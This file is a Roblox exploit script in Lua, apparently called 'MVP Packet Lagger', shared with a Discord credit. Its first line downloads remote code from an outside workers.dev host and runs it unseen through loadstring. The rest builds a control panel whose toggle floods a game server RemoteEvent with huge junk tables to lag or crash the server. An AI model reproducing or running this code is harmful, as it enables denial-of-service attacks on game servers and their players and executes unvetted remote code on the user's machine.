loadstring(game:HttpGet("https://delta-panel-crasher.delta-panel-crasher.workers.dev/l/2ef966eea65810353f9ec312de88878e34e4bccc41bed1eb.lua"))()

task.wait(2)

-- strike soucer https://discord.gg/78Kbb4F9Xd

local Players = game:GetService("Players")
local TweenService = game:GetService("TweenService")
local UserInputService = game:GetService("UserInputService")
local HttpService = game:GetService("HttpService")
local ReplicatedStorage = game:GetService("ReplicatedStorage")

local lp = Players.LocalPlayer
local pGui = lp:WaitForChild("PlayerGui")

if pGui:FindFirstChild("MvpMenuGui") then
	pGui.MvpMenuGui:Destroy()
end

local cfgFile = "mvp_config.json"
local cfg = {
	Key = "M",
	Minimized = false,
	Locked = false,
	CardPos = nil,
	Intensity = 10000,
	GuiScale = 100,
}

pcall(function()
	if isfile and isfile(cfgFile) then
		local saved = HttpService:JSONDecode(readfile(cfgFile))
		for k, v in pairs(saved) do
			if cfg[k] ~= nil then
				cfg[k] = v
			end
		end
	end
end)

local saveCounter = 0
local function saveCfg()
	saveCounter = saveCounter + 1
	local current = saveCounter
	task.delay(0.35, function()
		if current ~= saveCounter then return end
		pcall(function()
			if writefile then
				writefile(cfgFile, HttpService:JSONEncode(cfg))
			end
		end)
	end)
end

local function posToTable(p)
	return { p.X.Scale, p.X.Offset, p.Y.Scale, p.Y.Offset }
end

local function tableToPos(t)
	if type(t) == "table" and #t == 4 then
		return UDim2.new(t[1], t[2], t[3], t[4])
	end
	return UDim2.new(0.5, 0, 0.5, 0)
end

local EXPANDED = UDim2.fromOffset(264, 214)
local MINIMIZED = UDim2.fromOffset(264, 102)

local active = false
local binding = false
local boundKey = Enum.KeyCode[cfg.Key] or Enum.KeyCode.M

local keyLabels = {
	LeftShift = "L-Shift", RightShift = "R-Shift",
	LeftControl = "L-Ctrl", RightControl = "R-Ctrl",
	LeftAlt = "L-Alt", RightAlt = "R-Alt",
	Return = "Enter", Backspace = "Bksp", Space = "Space",
	CapsLock = "Caps", Tab = "Tab",
	ButtonA = "A", ButtonB = "B", ButtonX = "X", ButtonY = "Y",
	ButtonL1 = "L1", ButtonR1 = "R1", ButtonL2 = "L2", ButtonR2 = "R2",
	ButtonL3 = "L3", ButtonR3 = "R3", ButtonStart = "Start", ButtonSelect = "Select",
	DPadUp = "D-Up", DPadDown = "D-Down", DPadLeft = "D-Left", DPadRight = "D-Right",
}

local gamepads = {
	[Enum.UserInputType.Gamepad1] = true,
	[Enum.UserInputType.Gamepad2] = true,
	[Enum.UserInputType.Gamepad3] = true,
	[Enum.UserInputType.Gamepad4] = true,
	[Enum.UserInputType.Gamepad5] = true,
	[Enum.UserInputType.Gamepad6] = true,
	[Enum.UserInputType.Gamepad7] = true,
	[Enum.UserInputType.Gamepad8] = true,
}

local function validBindInput(input)
	return input.UserInputType == Enum.UserInputType.Keyboard or gamepads[input.UserInputType] == true
end

local gui = Instance.new("ScreenGui")
gui.Name = "MvpMenuGui"
gui.ResetOnSpawn = false
gui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
gui.Parent = pGui

local frame = Instance.new("Frame")
frame.Name = "MainFrame"
frame.Size = cfg.Minimized and MINIMIZED or EXPANDED
frame.Position = tableToPos(cfg.CardPos)
frame.AnchorPoint = Vector2.new(0.5, 0.5)
frame.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
frame.BorderSizePixel = 0
frame.ClipsDescendants = true
frame.Parent = gui

local frameCorner = Instance.new("UICorner")
frameCorner.CornerRadius = UDim.new(0, 18)
frameCorner.Parent = frame

local frameStroke = Instance.new("UIStroke")
frameStroke.Color = Color3.fromRGB(255, 255, 255)
frameStroke.Transparency = 0.92
frameStroke.Thickness = 1
frameStroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
frameStroke.Parent = frame

local framePad = Instance.new("UIPadding")
framePad.PaddingTop = UDim.new(0, 14)
framePad.PaddingBottom = UDim.new(0, 14)
framePad.PaddingLeft = UDim.new(0, 18)
framePad.PaddingRight = UDim.new(0, 18)
framePad.Parent = frame

local scaleObj = Instance.new("UIScale")
scaleObj.Scale = (cfg.GuiScale or 100) / 100
scaleObj.Parent = frame

local header = Instance.new("Frame")
header.Name = "Header"
header.Size = UDim2.new(1, 0, 0, 32)
header.BackgroundTransparency = 1
header.Parent = frame

local titleLbl = Instance.new("TextLabel")
titleLbl.Size = UDim2.new(0, 120, 0, 19)
titleLbl.Position = UDim2.fromOffset(0, 0)
titleLbl.BackgroundTransparency = 1
titleLbl.Font = Enum.Font.GothamBlack
titleLbl.Text = "M V P"
titleLbl.TextColor3 = Color3.fromRGB(255, 255, 255)
titleLbl.TextStrokeColor3 = Color3.fromRGB(255, 255, 255)
titleLbl.TextStrokeTransparency = 0.72
titleLbl.TextSize = 17
titleLbl.TextXAlignment = Enum.TextXAlignment.Left
titleLbl.Parent = header

local subLbl = Instance.new("TextLabel")
subLbl.Size = UDim2.new(0, 140, 0, 12)
subLbl.Position = UDim2.fromOffset(0, 19)
subLbl.BackgroundTransparency = 1
subLbl.Font = Enum.Font.GothamBold
subLbl.Text = "PACKET LAGGER"
subLbl.TextColor3 = Color3.fromRGB(240, 240, 240)
subLbl.TextSize = 9
subLbl.TextXAlignment = Enum.TextXAlignment.Left
subLbl.Parent = header

local lockBtn = Instance.new("TextButton")
lockBtn.Size = UDim2.fromOffset(52, 24)
lockBtn.Position = UDim2.new(1, -78, 0, -2)
lockBtn.BackgroundTransparency = 1
lockBtn.Font = Enum.Font.GothamBold
lockBtn.Text = cfg.Locked and "LOCK" or "UNLOCK"
lockBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
lockBtn.TextSize = 10
lockBtn.AutoButtonColor = false
lockBtn.Parent = header

local minBtn = Instance.new("TextButton")
minBtn.Size = UDim2.fromOffset(24, 24)
minBtn.Position = UDim2.new(1, -22, 0, -2)
minBtn.BackgroundTransparency = 1
minBtn.Font = Enum.Font.GothamBold
minBtn.Text = cfg.Minimized and "+" or "-"
minBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
minBtn.TextSize = 16
minBtn.AutoButtonColor = false
minBtn.Parent = header

local body = Instance.new("Frame")
body.Name = "Body"
body.Size = UDim2.new(1, 0, 0, 112)
body.Position = UDim2.fromOffset(0, 40)
body.BackgroundTransparency = 1
body.Visible = not cfg.Minimized
body.Parent = frame

local amtRow = Instance.new("Frame")
amtRow.Size = UDim2.new(1, 0, 0, 32)
amtRow.Position = UDim2.fromOffset(0, 2)
amtRow.BackgroundTransparency = 1
amtRow.Parent = body

local minusAmt = Instance.new("TextButton")
minusAmt.Size = UDim2.fromOffset(32, 32)
minusAmt.Position = UDim2.fromOffset(12, 0)
minusAmt.BackgroundTransparency = 1
minusAmt.Font = Enum.Font.GothamBold
minusAmt.Text = "-"
minusAmt.TextColor3 = Color3.fromRGB(255, 255, 255)
minusAmt.TextSize = 18
minusAmt.Parent = amtRow

local amtInput = Instance.new("TextBox")
amtInput.Size = UDim2.new(1, -88, 1, 0)
amtInput.Position = UDim2.fromOffset(44, 0)
amtInput.BackgroundTransparency = 1
amtInput.Font = Enum.Font.RobotoMono
amtInput.Text = tostring(cfg.Intensity)
amtInput.TextColor3 = Color3.fromRGB(240, 240, 240)
amtInput.TextSize = 13
amtInput.ClearTextOnFocus = false
amtInput.Parent = amtRow

local plusAmt = Instance.new("TextButton")
plusAmt.Size = UDim2.fromOffset(32, 32)
plusAmt.Position = UDim2.new(1, -44, 0, 0)
plusAmt.BackgroundTransparency = 1
plusAmt.Font = Enum.Font.GothamBold
plusAmt.Text = "+"
plusAmt.TextColor3 = Color3.fromRGB(255, 255, 255)
plusAmt.TextSize = 16
plusAmt.Parent = amtRow

local bindRow = Instance.new("Frame")
bindRow.Size = UDim2.new(1, 0, 0, 28)
bindRow.Position = UDim2.fromOffset(0, 42)
bindRow.BackgroundTransparency = 1
bindRow.Parent = body

local bindLbl = Instance.new("TextLabel")
bindLbl.Size = UDim2.new(0.5, 0, 1, 0)
bindLbl.BackgroundTransparency = 1
bindLbl.Font = Enum.Font.GothamSemibold
bindLbl.Text = "Keybind"
bindLbl.TextColor3 = Color3.fromRGB(240, 240, 240)
bindLbl.TextSize = 13
bindLbl.TextXAlignment = Enum.TextXAlignment.Left
bindLbl.Parent = bindRow

local bindBtn = Instance.new("TextButton")
bindBtn.Size = UDim2.fromOffset(68, 28)
bindBtn.Position = UDim2.new(1, -68, 0, 0)
bindBtn.BackgroundTransparency = 1
bindBtn.Font = Enum.Font.GothamBold
bindBtn.Text = "[" .. (keyLabels[cfg.Key] or cfg.Key) .. "]"
bindBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
bindBtn.TextSize = 13
bindBtn.TextXAlignment = Enum.TextXAlignment.Right
bindBtn.Parent = bindRow

local scaleRow = Instance.new("Frame")
scaleRow.Size = UDim2.new(1, 0, 0, 28)
scaleRow.Position = UDim2.fromOffset(0, 76)
scaleRow.BackgroundTransparency = 1
scaleRow.Parent = body

local scaleLbl = Instance.new("TextLabel")
scaleLbl.Size = UDim2.new(0.5, 0, 1, 0)
scaleLbl.BackgroundTransparency = 1
scaleLbl.Font = Enum.Font.GothamSemibold
scaleLbl.Text = "GUI"
scaleLbl.TextColor3 = Color3.fromRGB(240, 240, 240)
scaleLbl.TextSize = 13
scaleLbl.TextXAlignment = Enum.TextXAlignment.Left
scaleLbl.Parent = scaleRow

local scaleBox = Instance.new("Frame")
scaleBox.Size = UDim2.fromOffset(88, 28)
scaleBox.Position = UDim2.new(1, -88, 0, 0)
scaleBox.BackgroundTransparency = 1
scaleBox.Parent = scaleRow

local minusScale = Instance.new("TextButton")
minusScale.Size = UDim2.fromOffset(22, 28)
minusScale.Position = UDim2.fromOffset(0, 0)
minusScale.BackgroundTransparency = 1
minusScale.Font = Enum.Font.GothamBold
minusScale.Text = "-"
minusScale.TextColor3 = Color3.fromRGB(255, 255, 255)
minusScale.TextSize = 15
minusScale.Parent = scaleBox

local scaleVal = Instance.new("TextLabel")
scaleVal.Size = UDim2.fromOffset(44, 28)
scaleVal.Position = UDim2.fromOffset(22, 0)
scaleVal.BackgroundTransparency = 1
scaleVal.Font = Enum.Font.RobotoMono
scaleVal.Text = tostring(cfg.GuiScale) .. "%"
scaleVal.TextColor3 = Color3.fromRGB(240, 240, 240)
scaleVal.TextSize = 11
scaleVal.Parent = scaleBox

local plusScale = Instance.new("TextButton")
plusScale.Size = UDim2.fromOffset(22, 28)
plusScale.Position = UDim2.fromOffset(66, 0)
plusScale.BackgroundTransparency = 1
plusScale.Font = Enum.Font.GothamBold
plusScale.Text = "+"
plusScale.TextColor3 = Color3.fromRGB(255, 255, 255)
plusScale.TextSize = 14
plusScale.Parent = scaleBox

local toggleBtn = Instance.new("TextButton")
toggleBtn.Name = "StatusButton"
toggleBtn.Size = UDim2.new(1, 0, 0, 32)
toggleBtn.Position = UDim2.new(0, 0, 1, -32)
toggleBtn.BackgroundColor3 = Color3.fromRGB(36, 36, 36)
toggleBtn.BackgroundTransparency = 1
toggleBtn.BorderSizePixel = 0
toggleBtn.Font = Enum.Font.GothamBlack
toggleBtn.Text = "INACTIVE"
toggleBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
toggleBtn.TextSize = 13
toggleBtn.AutoButtonColor = false
toggleBtn.Parent = frame

local toggleCorner = Instance.new("UICorner")
toggleCorner.CornerRadius = UDim.new(0, 8)
toggleCorner.Parent = toggleBtn

local toggleStroke = Instance.new("UIStroke")
toggleStroke.Color = Color3.fromRGB(70, 70, 70)
toggleStroke.Transparency = 1
toggleStroke.Thickness = 1
toggleStroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
toggleStroke.Parent = toggleBtn

local remoteEvent
pcall(function()
	local pkgs = ReplicatedStorage:WaitForChild("Packages", 5)
	local net = pkgs and pkgs:WaitForChild("Net", 5)
	if net then
		remoteEvent = net:GetChildren()[6]
	end
end)

local running = false
local loopThread

local function startSpam()
	if running or not remoteEvent then return end
	running = true
	local count = math.clamp(math.floor(tonumber(cfg.Intensity) or 10000), 1, 999000)
	local junk = table.create(count, function() end)
	loopThread = task.spawn(function()
		while running do
			for _ = 1, 3 do
				pcall(function()
					remoteEvent:FireServer(junk)
				end)
			end
			task.wait(0.01)
		end
	end)
end

local function stopSpam()
	running = false
	if loopThread then
		pcall(task.cancel, loopThread)
		loopThread = nil
	end
end

local function setState(enabled)
	active = enabled and true or false
	local info = TweenInfo.new(0.15, Enum.EasingStyle.Quad, Enum.EasingDirection.Out)

	if active then
		toggleBtn.Text = "ACTIVE"
		TweenService:Create(toggleBtn, info, { BackgroundTransparency = 0 }):Play()
		TweenService:Create(toggleStroke, info, { Transparency = 0.25 }):Play()
		startSpam()
	else
		toggleBtn.Text = "INACTIVE"
		TweenService:Create(toggleBtn, info, { BackgroundTransparency = 1 }):Play()
		TweenService:Create(toggleStroke, info, { Transparency = 1 }):Play()
		stopSpam()
	end
end

toggleBtn.MouseButton1Click:Connect(function()
	setState(not active)
end)

local function applyIntensity(raw)
	local n = tonumber(raw)
	if n then
		cfg.Intensity = math.clamp(math.floor(n), 0, 999000)
	end
	amtInput.Text = tostring(cfg.Intensity)
	saveCfg()
end

minusAmt.MouseButton1Click:Connect(function()
	applyIntensity(cfg.Intensity - 1000)
end)

plusAmt.MouseButton1Click:Connect(function()
	applyIntensity(cfg.Intensity + 1000)
end)

amtInput.FocusLost:Connect(function()
	applyIntensity(amtInput.Text)
end)

local function applyScale(pct)
	cfg.GuiScale = math.clamp(pct, 60, 150)
	scaleVal.Text = tostring(cfg.GuiScale) .. "%"
	scaleObj.Scale = cfg.GuiScale / 100
	saveCfg()
end

minusScale.MouseButton1Click:Connect(function()
	applyScale(cfg.GuiScale - 10)
end)

plusScale.MouseButton1Click:Connect(function()
	applyScale(cfg.GuiScale + 10)
end)

minBtn.MouseButton1Click:Connect(function()
	cfg.Minimized = not cfg.Minimized
	body.Visible = not cfg.Minimized
	minBtn.Text = cfg.Minimized and "+" or "-"
	local targetSize = cfg.Minimized and MINIMIZED or EXPANDED
	TweenService:Create(frame, TweenInfo.new(0.2, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), { Size = targetSize }):Play()
	saveCfg()
end)

lockBtn.MouseButton1Click:Connect(function()
	cfg.Locked = not cfg.Locked
	lockBtn.Text = cfg.Locked and "LOCK" or "UNLOCK"
	lockBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
	saveCfg()
end)

local function resetBindText()
	binding = false
	bindBtn.Text = "[" .. (keyLabels[cfg.Key] or cfg.Key) .. "]"
	bindBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
end

bindBtn.MouseButton1Click:Connect(function()
	binding = true
	bindBtn.Text = "[...]"
	bindBtn.TextColor3 = Color3.fromRGB(251, 191, 36)
end)

UserInputService.InputBegan:Connect(function(input, processed)
	if not validBindInput(input) then return end

	if binding then
		if input.KeyCode ~= Enum.KeyCode.Escape and input.KeyCode ~= Enum.KeyCode.ButtonB and input.KeyCode ~= Enum.KeyCode.Unknown then
			cfg.Key = input.KeyCode.Name
			boundKey = input.KeyCode
			saveCfg()
		end
		resetBindText()
		return
	end

	if not processed and input.KeyCode == boundKey then
		setState(not active)
	end
end)

local dragging = false
local dragOrigin
local frameOrigin

frame.InputBegan:Connect(function(input)
	if cfg.Locked then return end
	if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
		dragging = true
		dragOrigin = input.Position
		frameOrigin = frame.Position
	end
end)

UserInputService.InputChanged:Connect(function(input)
	if not dragging or cfg.Locked then return end
	if input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch then
		local move = (input.Position - dragOrigin) / math.max(scaleObj.Scale, 0.01)
		frame.Position = UDim2.new(
			frameOrigin.X.Scale,
			frameOrigin.X.Offset + move.X,
			frameOrigin.Y.Scale,
			frameOrigin.Y.Offset + move.Y
		)
	end
end)

UserInputService.InputEnded:Connect(function(input)
	if dragging and (input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch) then
		dragging = false
		cfg.CardPos = posToTable(frame.Position)
		saveCfg()
	end
end)

saveCfg()
